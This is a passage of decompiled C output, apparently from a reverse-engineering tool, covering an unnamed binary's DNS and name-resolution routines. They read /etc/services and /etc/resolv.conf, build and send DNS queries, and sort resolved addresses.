      uVar10 = -(uint)((1L << ((byte)*puVar5 & 0x3f) & 0x102004U) == 0) & 0xfffffff5;
    }
    return uVar10;
  }
  uVar11 = 0;
  uVar10 = 0;
LAB_00401117:
  do {
    do {
      lVar8 = FUN_00402d9c(local_640,0x200,lVar4);
      if ((lVar8 == 0) || (0x2f < (int)uVar10)) {
        FUN_00402c18(lVar4);
        if (uVar10 != 0) {
          return uVar10;
        }
        return uVar11;
      }
      puVar6 = (undefined1 *)FUN_00405200(local_640,0x23);
      if (puVar6 != (undefined1 *)0x0) {
        *puVar6 = 10;
        puVar6[1] = 0;
      }
      pcVar7 = local_640;
      do {
        pcVar7 = (char *)FUN_00405810(pcVar7 + 1,param_3);
        if (pcVar7 == (char *)0x0) goto LAB_00401117;
      } while (((4 < (int)pcVar7[-1] - 9U) && (pcVar7[-1] != ' ')) ||
              ((4 < (int)pcVar7[lVar3] - 9U && (pcVar7[lVar3] != ' '))));
      for (pcVar7 = local_640; (((int)*pcVar7 & 0xdfU) != 0 && (4 < (int)*pcVar7 - 9U));
          pcVar7 = pcVar7 + 1) {
      }
      *pcVar7 = '\0';
      iVar2 = FUN_004081be((long)(int)uVar10 * 0x1c + param_1,local_640,param_4);
    } while (iVar2 == 0);
    if (iVar2 != 1) {
      uVar11 = 0xfffffffe;
      goto LAB_00401117;
    }
    uVar10 = uVar10 + 1;
    do {
      pcVar7 = pcVar7 + 1;
      cVar1 = *pcVar7;
      pcVar9 = pcVar7;
      if (cVar1 == '\0') goto LAB_004011f2;
    } while (((int)cVar1 - 9U < 5) || (cVar1 == ' '));
    for (; (((int)*pcVar9 & 0xdfU) != 0 && (4 < (int)*pcVar9 - 9U)); pcVar9 = pcVar9 + 1) {
    }
LAB_004011f2:
    *pcVar9 = '\0';
    iVar2 = FUN_00400ffe(pcVar7);
    if (iVar2 != 0) {
      FUN_00405953(param_2,pcVar7,pcVar9 + (1 - (long)pcVar7));
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00401321 @ 00401321
// ---------------------------------------------------------

int FUN_00401321(undefined8 param_1,undefined8 param_2,undefined8 param_3,int param_4,
                undefined8 param_5)

{
  int iVar1;
  int iVar2;
  long lVar3;
  undefined1 *puVar4;
  int iVar5;
  undefined8 *puVar6;
  int local_6b0 [4];
  undefined1 *local_6a0;
  undefined1 *local_698;
  undefined1 *local_690;
  undefined1 *local_688;
  undefined8 local_680;
  undefined8 local_678;
  int local_670;
  undefined1 local_668 [280];
  undefined1 local_550 [280];
  undefined1 local_438 [3];
  byte local_435;
  undefined1 local_238 [520];
  
  local_698 = local_550;
  local_688 = local_238;
  puVar6 = &local_680;
  for (lVar3 = 6; lVar3 != 0; lVar3 = lVar3 + -1) {
    *(undefined4 *)puVar6 = 0;
    puVar6 = (undefined8 *)((long)puVar6 + 4);
  }
  local_6a0 = local_668;
  local_690 = local_438;
  local_680 = param_1;
  local_678 = param_2;
  if (param_4 == 10) {
    iVar2 = 0;
  }
  else {
    local_6b0[0] = FUN_00401e9a(0,param_3,1,1,0,0,0,local_668,0x118);
    if (local_6b0[0] == -1) {
      return -2;
    }
    iVar5 = 1;
    iVar2 = 1;
    if (param_4 == 2) goto LAB_0040141b;
  }
  iVar5 = iVar2 + 1;
  iVar1 = FUN_00401e9a(0,param_3,1,0x1c,0,0,0,local_668 + (long)iVar2 * 0x118,0x118);
  local_6b0[iVar2] = iVar1;
  if (iVar1 == -1) {
    return -2;
  }
LAB_0040141b:
  lVar3 = 0;
  iVar2 = FUN_0040203d(iVar5,&local_6a0,local_6b0,&local_690,local_6b0 + 2,0x200,param_5);
  puVar4 = local_438;
  if (iVar2 < 0) {
    return -0xb;
  }
  for (; (int)lVar3 < iVar5; lVar3 = lVar3 + 1) {
    FUN_0040801b(puVar4,local_6b0[lVar3 + 2],&LAB_00401250,&local_680);
    puVar4 = puVar4 + 0x200;
  }
  if (local_670 != 0) {
    return local_670;
  }
  if ((local_6b0[2] < 4) || (local_435 = local_435 & 0xf, local_435 == 2)) {
    return -3;
  }
  if (local_435 == 0) {
    return -2;
  }
  if (local_435 != 3) {
    return -4;
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_004014c2 @ 004014c2
// ---------------------------------------------------------

undefined1  [16] FUN_004014c2(long param_1)

{
  byte bVar1;
  int iVar2;
  undefined *puVar3;
  int iVar4;
  undefined1 auVar5 [16];
  undefined8 uStack_28;
  
  iVar4 = 0;
  puVar3 = &DAT_00409720;
  while( true ) {
    bVar1 = puVar3[0x10];
    iVar2 = FUN_004051c0(param_1,puVar3);
    if ((iVar2 == 0) &&
       ((*(byte *)(param_1 + (ulong)bVar1) & puVar3[0x11]) ==
        (&DAT_00409720)[(long)iVar4 * 0x14 + (ulong)bVar1])) break;
    iVar4 = iVar4 + 1;
    puVar3 = puVar3 + 0x14;
  }
  auVar5._8_8_ = uStack_28;
  auVar5._0_8_ = puVar3;
  return auVar5;
}


// ---------------------------------------------------------
// Function: FUN_00401519 @ 00401519
// ---------------------------------------------------------

byte FUN_00401519(int *param_1)

{
  char cVar1;
  byte bVar2;
  
  cVar1 = (char)*param_1;
  if (cVar1 == -1) {
    return *(byte *)((long)param_1 + 1) & 0xf;
  }
  if ((((cVar1 != -2) || (bVar2 = 2, (*param_1 & 0xc000) != 0x8000)) &&
      (((*param_1 != 0 || (((param_1[1] != 0 || (param_1[2] != 0)) || ((char)param_1[3] != '\0'))))
       || (((*(char *)((long)param_1 + 0xd) != '\0' || (*(char *)((long)param_1 + 0xe) != '\0')) ||
           (bVar2 = 2, *(char *)((long)param_1 + 0xf) != '\x01')))))) && (bVar2 = 0xe, cVar1 == -2))
  {
    bVar2 = ((*param_1 & 0xc000) != 0xc000) * '\t' + 5;
  }
  return bVar2;
}


// ---------------------------------------------------------
// Function: FUN_0040158e @ 0040158e
// ---------------------------------------------------------

uint FUN_0040158e(uint *param_1,undefined1 *param_2,long param_3,int param_4,uint param_5)

{
  char cVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  long lVar7;
  ulong uVar8;
  long lVar9;
  uint uVar10;
  uint *puVar11;
  undefined8 uVar12;
  uint uVar13;
  uint uVar14;
  ushort *puVar15;
  uint *puVar16;
  uint *puVar17;
  ushort *puVar18;
  byte *pbVar19;
  long lVar20;
  ulong uVar21;
  uint uVar22;
  byte bVar23;
  undefined4 local_1a4;
  undefined4 local_1a0;
  undefined1 local_19c [8];
  byte local_194 [84];
  uint local_140;
  ushort local_138 [4];
  byte local_130 [16];
  uint local_120;
  
  bVar23 = 0;
  *param_2 = 0;
  if (param_3 != 0) {
    lVar7 = FUN_00405430(param_3,0xff);
    if (0xfd < lVar7 - 1U) {
      return 0xfffffffe;
    }
    FUN_00405953(param_2,param_3,lVar7 + 1);
  }
  if ((param_5 & 8) != 0) {
    if (param_4 == 10) {
      param_4 = 0;
    }
    else {
      param_5 = param_5 - 8;
    }
  }
  if (param_3 != 0) {
    uVar13 = FUN_004081be(param_1,param_3,param_4);
    if (uVar13 == 0) {
      if ((param_5 & 4) != 0) {
        return 0xfffffffe;
      }
      uVar13 = FUN_00401053(param_1,param_2,param_3,param_4);
      if (uVar13 == 0) {
        iVar3 = FUN_004025f1(local_19c,local_138,0x100);
        if (iVar3 < 0) {
          return 0xffffffff;
        }
        uVar8 = 0;
        for (uVar21 = 0; *(char *)(param_3 + uVar21) != '\0'; uVar21 = uVar21 + 1) {
          uVar8 = uVar8 + (*(char *)(param_3 + uVar21) == '.');
        }
        if ((local_140 <= uVar8) || (*(char *)(param_3 + -1 + uVar21) == '.')) {
          local_138[0] = local_138[0] & 0xff00;
        }
        if (0xff < uVar21) {
          return 0xfffffffe;
        }
        FUN_00405953(param_2,param_3,uVar21);
        param_2[uVar21] = 0x2e;
        puVar18 = local_138;
        do {
          do {
            puVar15 = puVar18;
            if ((char)*puVar15 == '\0') {
LAB_0040183f:
              param_2[uVar21] = 0;
              uVar13 = FUN_00401321(param_1,param_2,param_3,param_4,local_19c);
              if ((int)uVar13 < 1) {
                if (uVar13 == 0) {
                  return 0xfffffffe;
                }
                return uVar13;
              }
              goto LAB_00401879;
            }
            for (; ((int)(char)*puVar15 - 9U < 5 || (puVar18 = puVar15, (char)*puVar15 == ' '));
                puVar15 = (ushort *)((long)puVar15 + 1)) {
            }
            while ((((int)(char)*puVar18 & 0xdfU) != 0 && (4 < (int)(char)*puVar18 - 9U))) {
              puVar18 = (ushort *)((long)puVar18 + 1);
            }
            if (puVar15 == puVar18) goto LAB_0040183f;
            uVar8 = (long)puVar18 - (long)puVar15;
          } while (0xff - uVar21 <= uVar8);
          FUN_00405953(param_2 + uVar21 + 1,puVar15,uVar8);
          param_2[uVar21 + 1 + uVar8] = 0;
          uVar13 = FUN_00401321(param_1,param_2,param_2,param_4,local_19c);
        } while (uVar13 == 0);
      }
    }
    if ((int)uVar13 < 1) {
      return uVar13;
    }
    goto LAB_00401879;
  }
  uVar10 = param_5 & 1;
  if ((param_5 & 1) == 0) {
    if (param_4 != 10) {
      puVar11 = param_1;
      for (lVar7 = 7; lVar7 != 0; lVar7 = lVar7 + -1) {
        *puVar11 = uVar10;
        puVar11 = puVar11 + (ulong)bVar23 * -2 + 1;
      }
      *param_1 = 2;
      *(undefined1 *)(param_1 + 2) = 0x7f;
      *(undefined1 *)((long)param_1 + 0xb) = 1;
      if (param_4 == 2) goto LAB_00401b6c;
      uVar10 = 1;
    }
    uVar13 = uVar10 + 1;
    puVar16 = param_1 + (long)(int)uVar10 * 7;
    puVar11 = puVar16;
    for (lVar7 = 7; lVar7 != 0; lVar7 = lVar7 + -1) {
      *puVar11 = 0;
      puVar11 = puVar11 + (ulong)bVar23 * -2 + 1;
    }
    *puVar16 = 10;
    *(undefined1 *)((long)puVar16 + 0x17) = 1;
  }
  else {
    if (param_4 == 10) {
      uVar10 = 0;
    }
    else {
      puVar11 = param_1;
      for (lVar7 = 7; lVar7 != 0; lVar7 = lVar7 + -1) {
        *puVar11 = 0;
        puVar11 = puVar11 + (ulong)bVar23 * -2 + 1;
      }
      *param_1 = 2;
      if (param_4 == 2) {
LAB_00401b6c:
        uVar13 = 1;
        goto LAB_00401879;
      }
    }
    uVar13 = uVar10 + 1;
    puVar11 = param_1 + (long)(int)uVar10 * 7;
    for (lVar7 = 7; lVar7 != 0; lVar7 = lVar7 + -1) {
      *puVar11 = 0;
      puVar11 = puVar11 + (ulong)bVar23 * -2 + 1;
    }
    param_1[(long)(int)uVar10 * 7] = 10;
  }
LAB_00401879:
  if ((param_5 & 8) != 0) {
    uVar22 = param_5 & 0x10;
    uVar10 = uVar13;
    if ((param_5 & 0x10) == 0) {
      lVar7 = 0;
      do {
        lVar9 = (long)(int)lVar7;
        if (param_1[lVar7 * 7] == 10) {
          if ((int)lVar7 < (int)uVar13) {
            puVar11 = param_1 + lVar9 * 7;
            do {
              if (*puVar11 == 10) {
                lVar20 = (long)(int)uVar22;
                uVar22 = uVar22 + 1;
                puVar16 = puVar11;
                puVar17 = param_1 + lVar20 * 7;
                for (lVar7 = 7; lVar7 != 0; lVar7 = lVar7 + -1) {
                  *puVar17 = *puVar16;
                  puVar16 = puVar16 + (ulong)bVar23 * -2 + 1;
                  puVar17 = puVar17 + (ulong)bVar23 * -2 + 1;
                }
              }
              lVar9 = lVar9 + 1;
              puVar11 = puVar11 + 7;
              uVar10 = uVar22;
            } while ((int)lVar9 < (int)uVar13);
          }
          break;
        }
        lVar7 = lVar7 + 1;
      } while ((int)lVar7 < (int)uVar13);
    }
    puVar11 = param_1 + 5;
    for (uVar13 = 0; uVar10 != uVar13; uVar13 = uVar13 + 1) {
      if (puVar11[-5] == 2) {
        FUN_00405953(puVar11,puVar11 + -3,4);
        FUN_00405953(puVar11 + -3,&DAT_00409798,0xc);
        puVar11[-5] = 10;
      }
      puVar11 = puVar11 + 7;
    }
  }
  if ((1 < (int)uVar13) && (lVar7 = 0, param_4 != 2)) {
    for (; param_1[lVar7 * 7] == 2; lVar7 = lVar7 + 1) {
      if (uVar13 == (uint)lVar7) {
        return uVar13;
      }
    }
    FUN_00405a86(1,&local_1a4);
    iVar3 = 0;
    puVar11 = param_1 + 2;
    do {
      uVar10 = puVar11[-2];
      puVar18 = local_138;
      for (lVar7 = 7; lVar7 != 0; lVar7 = lVar7 + -1) {
        puVar18[0] = 0;
        puVar18[1] = 0;
        puVar18 = puVar18 + ((ulong)bVar23 * -2 + 1) * 2;
      }
      local_120 = puVar11[-1];
      local_138[0] = 10;
      local_138[1] = 0xffff;
      if (uVar10 == 10) {
        uVar12 = 0x10;
        pbVar19 = local_130;
      }
      else {
        FUN_00405953(local_130,&DAT_00409798,0xc);
        pbVar19 = local_130 + 0xc;
        uVar12 = 4;
      }
      FUN_00405953(pbVar19,puVar11,uVar12);
      lVar7 = FUN_004014c2(local_130);
      iVar4 = FUN_00401519(local_130);
      cVar1 = *(char *)(lVar7 + 0x13);
      bVar2 = *(byte *)(lVar7 + 0x12);
      iVar5 = FUN_004029ec(10,0x80002,0x11);
      if (iVar5 < 0) {
        uVar22 = 0;
        uVar10 = 0;
      }
      else {
        iVar6 = FUN_00400d28(iVar5,local_138,0x1c);
        if (iVar6 == 0) {
          local_1a0 = 0x1c;
          uVar10 = 0x40000000;
          iVar6 = FUN_0040819d(iVar5,local_19c,&local_1a0);
          uVar22 = 0;
          if (iVar6 == 0) {
            iVar6 = FUN_00401519(local_194);
            uVar10 = 0x40000000;
            if (iVar4 == iVar6) {
              uVar10 = 0x60000000;
            }
            lVar7 = FUN_004014c2(local_194);
            if (cVar1 == *(char *)(lVar7 + 0x13)) {
              uVar10 = uVar10 | 0x10000000;
            }
            uVar22 = 0;
            do {
              if (((uint)(local_194[uVar22 >> 3] ^ local_130[uVar22 >> 3]) &
                  0x80 >> ((byte)uVar22 & 7)) != 0) break;
              uVar22 = uVar22 + 1;
            } while (uVar22 != 0x80);
          }
        }
        else {
          uVar22 = 0;
          uVar10 = 0;
        }
        FUN_00405b9b(iVar5);
      }
      uVar14 = 0x30 - iVar3;
      iVar3 = iVar3 + 1;
      puVar11[4] = (0xf - iVar4) * 0x10000 | uVar14 | (uint)bVar2 << 0x14 | uVar10 | uVar22 << 8;
      puVar11 = puVar11 + 7;
    } while (iVar3 < (int)uVar13);
    FUN_00404d42(param_1,(long)(int)uVar13,0x1c,&LAB_00401587);
    FUN_00405a86(local_1a4,0);
  }
  return uVar13;
}


// ---------------------------------------------------------
// Function: FUN_00401b8b @ 00401b8b
// ---------------------------------------------------------

int FUN_00401b8b(undefined2 *param_1,char *param_2,int param_3,int param_4,uint param_5)

{
  undefined2 *puVar1;
  int iVar2;
  ulong uVar3;
  long lVar4;
  long lVar5;
  uint *puVar6;
  undefined1 *puVar7;
  char *pcVar8;
  long lVar9;
  char *pcVar10;
  int iVar11;
  char *local_5b0;
  char local_5a8 [128];
  undefined1 local_528 [232];
  undefined1 local_440 [1040];
  
  local_5b0 = "";
  if (param_4 == 1) {
    if ((param_3 != 0) && (param_3 != 6)) {
      return -8;
    }
    param_3 = 6;
  }
  else if (param_4 == 2) {
    if ((param_3 != 0) && (param_3 != 0x11)) {
      return -8;
    }
    param_3 = 0x11;
  }
  else if (param_4 != 0) {
    if (param_2 != (char *)0x0) {
      return -8;
    }
    *param_1 = 0;
    *(char *)(param_1 + 1) = (char)param_3;
    *(char *)((long)param_1 + 3) = (char)param_4;
    return 1;
  }
  if (param_2 == (char *)0x0) {
    uVar3 = 0;
  }
  else {
    if (*param_2 == '\0') {
      return -8;
    }
    uVar3 = FUN_00405083(param_2,&local_5b0,10);
  }
  if (*local_5b0 == '\0') {
    if (uVar3 < 0x10000) {
      if (param_3 == 0x11) {
        iVar11 = 0;
      }
      else {
        *param_1 = (short)uVar3;
        *(undefined1 *)((long)param_1 + 3) = 1;
        *(undefined1 *)(param_1 + 1) = 6;
        iVar11 = 1;
        if (param_3 == 6) {
          return 1;
        }
      }
      param_1 = param_1 + (long)iVar11 * 2;
      *param_1 = (short)uVar3;
      *(undefined1 *)((long)param_1 + 3) = 2;
      *(undefined1 *)(param_1 + 1) = 0x11;
      return iVar11 + 1;
    }
  }
  else if ((param_5 & 0x400) == 0) {
    lVar4 = FUN_00405330(param_2);
    lVar5 = FUN_00402c1b("/etc/services",local_528,local_440,0x408);
    iVar11 = 0;
    if (lVar5 != 0) {
LAB_00401d2a:
      do {
        lVar9 = FUN_00402d9c(local_5a8,0x80,lVar5);
        if ((lVar9 == 0) || (1 < iVar11)) {
          FUN_00402c18(lVar5);
          if (iVar11 == 0) {
            return -8;
          }
          return iVar11;
        }
        puVar7 = (undefined1 *)FUN_00405200(local_5a8,0x23);
        pcVar8 = local_5a8;
        if (puVar7 != (undefined1 *)0x0) {
          *puVar7 = 10;
          puVar7[1] = 0;
        }
        while (pcVar8 = (char *)FUN_00405810(pcVar8,param_2), pcVar8 != (char *)0x0) {
          if ((((pcVar8 <= local_5a8) || ((int)pcVar8[-1] - 9U < 5)) || (pcVar8[-1] == ' ')) &&
             ((pcVar10 = local_5a8, ((int)pcVar8[lVar4] & 0xdfU) == 0 ||
              ((int)pcVar8[lVar4] - 9U < 5)))) goto LAB_00401d8a;
          pcVar8 = pcVar8 + 1;
        }
      } while( true );
    }
    puVar6 = (uint *)FUN_00400b9f();
    if (0x14 < *puVar6) {
      return -0xb;
    }
    if ((1L << ((byte)*puVar6 & 0x3f) & 0x102004U) == 0) {
      return -0xb;
    }
  }
  return -8;
LAB_00401d8a:
  for (; (((int)*pcVar10 & 0xdfU) != 0 && (4 < (int)*pcVar10 - 9U)); pcVar10 = pcVar10 + 1) {
  }
  uVar3 = FUN_00405083(pcVar10,&local_5b0,10);
  if ((uVar3 < 0x10000) && (pcVar10 != local_5b0)) {
    iVar2 = FUN_004053c0(local_5b0,&DAT_004097ce,4);
    if (iVar2 == 0) {
      if (param_3 == 6) goto LAB_00401d2a;
      lVar9 = (long)iVar11;
      iVar11 = iVar11 + 1;
      puVar1 = param_1 + lVar9 * 2;
      *puVar1 = (short)uVar3;
      *(undefined1 *)((long)puVar1 + 3) = 2;
      *(undefined1 *)(puVar1 + 1) = 0x11;
    }
    iVar2 = FUN_004053c0(local_5b0,&DAT_004097d3,4);
    if ((param_3 != 0x11) && (iVar2 == 0)) {
      lVar9 = (long)iVar11;
      iVar11 = iVar11 + 1;
      puVar1 = param_1 + lVar9 * 2;
      *puVar1 = (short)uVar3;
      *(undefined1 *)((long)puVar1 + 3) = 1;
      *(undefined1 *)(puVar1 + 1) = 6;
    }
  }
  goto LAB_00401d2a;
}


// ---------------------------------------------------------
// Function: FUN_00401e61 @ 00401e61
// ---------------------------------------------------------

void FUN_00401e61(void)

{
  FUN_00401e6c();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00401e6c @ 00401e6c
// ---------------------------------------------------------

void FUN_00401e6c(int param_1,undefined8 param_2,undefined8 param_3,int param_4,undefined8 param_5,
                 undefined8 param_6)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00405a49(0x2d,(long)param_1,param_2,param_3,(long)param_4,param_5,param_6);
  FUN_00400d00(uVar1);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00401e9a @ 00401e9a
// ---------------------------------------------------------

int FUN_00401e9a(uint param_1,long param_2,uint param_3,uint param_4)

{
  long lVar1;
  int iVar2;
  uint uVar3;
  ulong uVar4;
  long lVar5;
  int iVar6;
  undefined8 in_stack_00000010;
  int in_stack_00000018;
  undefined1 local_160 [16];
  char local_150 [5];
  undefined1 local_14b;
  char local_143 [275];
  
  uVar4 = FUN_00405430(param_2,0xff);
  if ((uVar4 != 0) && (*(char *)(param_2 + -1 + uVar4) == '.')) {
    uVar4 = uVar4 - 1;
  }
  iVar6 = (uVar4 != 0) + 0x11 + (int)uVar4;
  if ((((uVar4 < 0xfe) && (iVar6 <= in_stack_00000018)) && (param_1 < 0x10)) &&
     ((param_3 < 0x100 && (param_4 < 0x100)))) {
    FUN_00405985(local_150,0,(long)iVar6);
    local_150[2] = (char)param_1 * '\b' + '\x01';
    local_14b = 1;
    FUN_00405953(local_143,param_2,uVar4);
    iVar2 = 0xd;
    while (lVar1 = (long)iVar2, local_150[iVar2] != '\0') {
      do {
        lVar5 = lVar1;
        if (local_150[lVar5] == '\0') break;
        lVar1 = lVar5 + 1;
      } while (local_150[lVar5] != '.');
      if (0x3e < ((int)lVar5 - iVar2) - 1U) goto LAB_00401ef9;
      local_150[iVar2 + -1] = (char)lVar5 - (char)iVar2;
      iVar2 = (int)lVar5 + 1;
    }
    local_150[iVar2 + 1] = (char)param_4;
    local_150[iVar2 + 3] = (char)param_3;
    FUN_00405aec(0,local_160);
    uVar3 = SUB84(local_160._8_8_,2) + (int)local_160._8_8_ & 0xffff;
    local_150[1] = (char)uVar3;
    local_150[0] = (char)(uVar3 >> 8);
    FUN_00405953(in_stack_00000010,local_150,(long)iVar6);
  }
  else {
LAB_00401ef9:
    iVar6 = -1;
  }
  return iVar6;
}


// ---------------------------------------------------------
// Function: FUN_00402010 @ 00402010
// ---------------------------------------------------------

long FUN_00402010(void)

{
  long local_18;
  long local_10;
  
  FUN_00405aec(0,&local_18);
  return local_10 / 1000000 + local_18 * 1000;
}


// ---------------------------------------------------------
// Function: FUN_0040203d @ 0040203d
// ---------------------------------------------------------

undefined8
FUN_0040203d(int param_1,long param_2,long param_3,long param_4,long param_5,int param_6,
            long param_7)

{
  long *plVar1;
  undefined4 uVar2;
  char *pcVar3;
  long lVar4;
  byte bVar5;
  undefined2 uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  int *piVar12;
  long lVar13;
  long lVar14;
  short sVar15;
  undefined4 *puVar16;
  short *psVar17;
  undefined4 *puVar18;
  long lVar19;
  undefined4 uVar20;
  uint uVar21;
  uint local_144;
  long local_138;
  int local_128;
  int local_124;
  undefined4 local_d4;
  undefined4 local_d0;
  undefined4 local_cc;
  int local_c8;
  undefined2 local_c4;
  undefined1 local_c0 [24];
  short local_a8 [14];
  undefined4 local_8c [23];
  
  sVar15 = 2;
  uVar20 = 0x10;
  psVar17 = local_a8;
  for (lVar13 = 7; lVar13 != 0; lVar13 = lVar13 + -1) {
    psVar17[0] = 0;
    psVar17[1] = 0;
    psVar17 = psVar17 + 2;
  }
  lVar13 = param_7 + 8;
  puVar16 = local_8c;
  puVar18 = local_8c;
  for (lVar14 = 0x15; lVar14 != 0; lVar14 = lVar14 + -1) {
    *puVar18 = 0;
    puVar18 = puVar18 + 1;
  }
  FUN_00405a86(1,&local_d4);
  iVar7 = *(int *)(param_7 + 0x60) * 1000;
  local_144 = 0;
  iVar10 = *(int *)(param_7 + 0x58);
  for (; local_144 < *(uint *)(param_7 + 0x54); local_144 = local_144 + 1) {
    if (*(int *)(lVar13 + -8) == 2) {
      FUN_00405953(puVar16 + 1,lVar13,4);
      uVar6 = FUN_00400ff9(0x35);
      *(undefined2 *)puVar16 = 2;
      *(undefined2 *)((long)puVar16 + 2) = uVar6;
    }
    else {
      sVar15 = 10;
      uVar20 = 0x1c;
      FUN_00405953(puVar16 + 2,lVar13,0x10);
      uVar6 = FUN_00400ff9(0x35);
      *(undefined2 *)((long)puVar16 + 2) = uVar6;
      uVar2 = *(undefined4 *)(lVar13 + -4);
      *(undefined2 *)puVar16 = 10;
      puVar16[6] = uVar2;
    }
    puVar16 = puVar16 + 7;
    lVar13 = lVar13 + 0x1c;
  }
  local_a8[0] = sVar15;
  iVar8 = FUN_004029ec(sVar15,0x80802);
  if ((iVar8 < 0) && (sVar15 == 10)) {
    piVar12 = (int *)FUN_00400b9f();
    if (*piVar12 != 0x61) {
      return 0xffffffff;
    }
    iVar8 = FUN_004029ec(2,0x80802,0);
    sVar15 = 2;
  }
  if ((iVar8 < 0) || (iVar9 = FUN_00407ef0(iVar8,local_a8,uVar20), iVar9 < 0)) {
    return 0xffffffff;
  }
  FUN_00405a56(local_c0,&LAB_00402008,(long)iVar8);
  FUN_00405a86(local_d4,0);
  if (sVar15 == 10) {
    puVar16 = local_8c + 1;
    local_d0 = 0;
    FUN_004029c5(iVar8,0x29,0x1a,&local_d0,4);
    for (uVar21 = 0; local_144 != uVar21; uVar21 = uVar21 + 1) {
      if (*(short *)(puVar16 + -1) == 2) {
        FUN_00405953(puVar16 + 4,puVar16,4);
        FUN_00405953(puVar16 + 1,&DAT_004097d8,0xc);
        *(undefined2 *)(puVar16 + -1) = 10;
        *puVar16 = 0;
        puVar16[5] = 0;
      }
      puVar16 = puVar16 + 7;
    }
  }
  FUN_00405985(param_5,0,(long)param_1 << 2);
  local_c4 = 1;
  iVar10 = iVar7 / iVar10;
  local_c8 = iVar8;
  lVar14 = FUN_00402010();
  local_128 = 0;
  local_138 = lVar14 - iVar10;
  lVar13 = lVar14;
  do {
    if ((ulong)(long)iVar7 <= (ulong)(lVar13 - lVar14)) {
LAB_00402470:
      FUN_00405a62(local_c0,1);
      return 0;
    }
    lVar19 = 0;
    if ((ulong)(long)iVar10 <= (ulong)(lVar13 - local_138)) {
      for (; local_138 = lVar13, local_124 = param_1 * 2, (int)lVar19 < param_1; lVar19 = lVar19 + 1
          ) {
        if (*(int *)(param_5 + lVar19 * 4) == 0) {
          for (puVar16 = local_8c; puVar16 != local_8c + (ulong)local_144 * 7; puVar16 = puVar16 + 7
              ) {
            FUN_00402994(iVar8,*(undefined8 *)(param_2 + lVar19 * 8),
                         (long)*(int *)(param_3 + lVar19 * 4),0x4000,puVar16,uVar20);
          }
        }
      }
    }
    iVar9 = FUN_00402b75(&local_c8,1,(iVar10 - (int)lVar13) + (int)local_138);
    if (0 < iVar9) {
LAB_00402331:
      do {
        lVar13 = (long)local_128;
        plVar1 = (long *)(param_4 + lVar13 * 8);
        do {
          local_cc = uVar20;
          iVar9 = FUN_00401e6c(iVar8,*plVar1,(long)param_6,0,local_a8,&local_cc);
          if (iVar9 < 0) goto LAB_0040236c;
        } while (iVar9 < 4);
        puVar16 = local_8c;
        for (uVar21 = 0; local_144 != uVar21; uVar21 = uVar21 + 1) {
          iVar11 = FUN_004051c0(puVar16,local_a8,uVar20);
          puVar16 = puVar16 + 7;
          lVar19 = lVar13;
          if (iVar11 == 0) goto LAB_004023ed;
        }
      } while( true );
    }
LAB_0040236c:
    lVar13 = FUN_00402010();
  } while( true );
LAB_004023ed:
  iVar11 = (int)lVar19;
  if (param_1 <= iVar11) goto LAB_004024e6;
  pcVar3 = *(char **)(param_2 + lVar19 * 8);
  if ((*(char *)*plVar1 == *pcVar3) && (((char *)*plVar1)[1] == pcVar3[1])) goto LAB_0040241a;
  lVar19 = lVar19 + 1;
  goto LAB_004023ed;
LAB_004024e6:
  if (iVar11 != param_1) {
LAB_0040241a:
    lVar19 = (long)iVar11;
    piVar12 = (int *)(param_5 + lVar19 * 4);
    if (*piVar12 == 0) {
      lVar4 = *plVar1;
      bVar5 = *(byte *)(lVar4 + 3) & 0xf;
      if (bVar5 == 2) {
        if (local_124 != 0) {
          local_124 = local_124 + -1;
          FUN_00402994(iVar8,*(undefined8 *)(param_2 + lVar19 * 8),
                       (long)*(int *)(param_3 + lVar19 * 4),0x4000,local_8c + (long)(int)uVar21 * 7,
                       uVar20);
        }
      }
      else if ((bVar5 == 3) || (bVar5 == 0)) {
        *piVar12 = iVar9;
        if (iVar11 == local_128) {
          do {
            local_128 = (int)lVar13;
            if (param_1 <= local_128) goto LAB_00402463;
            lVar13 = lVar13 + 1;
          } while (*(int *)(param_5 + -4 + lVar13 * 4) != 0);
        }
        else {
          FUN_00405953(*(undefined8 *)(param_4 + lVar19 * 8),lVar4,(long)iVar9);
LAB_00402463:
          if (local_128 == param_1) goto LAB_00402470;
        }
      }
    }
  }
  goto LAB_00402331;
}


// ---------------------------------------------------------
// Function: FUN_00402581 @ 00402581
// ---------------------------------------------------------

undefined1  [16]
FUN_00402581(undefined4 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
            undefined8 param_5,undefined4 param_6)

{
  uint uVar1;
  undefined8 uVar2;
  undefined1 *puVar3;
  undefined1 auVar4 [16];
  undefined1 local_8c [108];
  
  uVar1 = FUN_004025f1(local_8c,0,0);
  uVar2 = 0xffffffff;
  puVar3 = (undefined1 *)(ulong)uVar1;
  if (-1 < (int)uVar1) {
    uVar2 = FUN_0040203d(param_1,param_2,param_3,param_4,param_5,param_6);
    puVar3 = local_8c;
  }
  auVar4._8_8_ = puVar3;
  auVar4._0_8_ = uVar2;
  return auVar4;
}


// ---------------------------------------------------------
// Function: FUN_004025f1 @ 004025f1
// ---------------------------------------------------------

undefined8 FUN_004025f1(long param_1,undefined1 *param_2,ulong param_3)

{
  int iVar1;
  byte *pbVar2;
  uint *puVar3;
  long lVar4;
  ulong uVar5;
  int iVar6;
  char *pcVar7;
  char *local_328;
  undefined1 local_320 [232];
  undefined1 local_238 [6];
  char local_232;
  char local_231 [4];
  char local_22d [245];
  undefined1 local_138 [264];
  
  *(undefined4 *)(param_1 + 0x5c) = 1;
  *(undefined4 *)(param_1 + 0x60) = 5;
  *(undefined4 *)(param_1 + 0x58) = 2;
  if (param_2 != (undefined1 *)0x0) {
    *param_2 = 0;
  }
  iVar6 = 0;
  pbVar2 = (byte *)FUN_00402c1b("/etc/resolv.conf",local_320,local_138,0x100);
  if (pbVar2 == (byte *)0x0) {
    puVar3 = (uint *)FUN_00400b9f();
    if (0x14 < *puVar3) {
      return 0xffffffff;
    }
    if ((1L << ((byte)*puVar3 & 0x3f) & 0x102004U) == 0) {
      return 0xffffffff;
    }
  }
  else {
LAB_004026bf:
    lVar4 = FUN_00402d9c(local_238,0x100,pbVar2);
    if (lVar4 != 0) {
      lVar4 = FUN_00405200(local_238,10);
